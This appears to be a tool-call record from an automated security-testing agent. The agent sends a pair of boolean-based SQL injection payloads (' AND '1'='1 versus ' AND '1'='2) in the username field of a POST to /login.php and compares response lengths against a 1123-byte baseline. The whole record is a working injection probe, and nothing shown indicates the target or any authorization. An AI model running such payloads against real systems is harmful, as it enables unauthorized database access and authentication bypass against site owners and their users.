# Action Call Record

## Action

- Name: tool_compose
- Human Readable Thought: 发送布尔差异payload对，对比1123B基线

## Params

```json
{"@action":"tool_compose","human_readable_thought":"发送布尔差异payload对，对比1123B基线","identifier":"sqli_bool_diff_login_password","tool_compose_payload":"[{\"call_id\":\"sqli_bool_true\",\"tool_name\":\"batch_do_http_request\",\"call_intent\":\"POST /login.php body username=' AND '1'='1'\u0026password=x，输出响应长度与内容供与1123B基线及false对照\",\"depends_on\":[]},{\"call_id\":\"sqli_bool_false\",\"tool_name\":\"batch_do_http_request\",\"call_intent\":\"POST /login.php body username=' AND '1'='2'\u0026password=x，输出响应长度与内容作为布尔差异对照\",\"depends_on\":[]}]"}
```

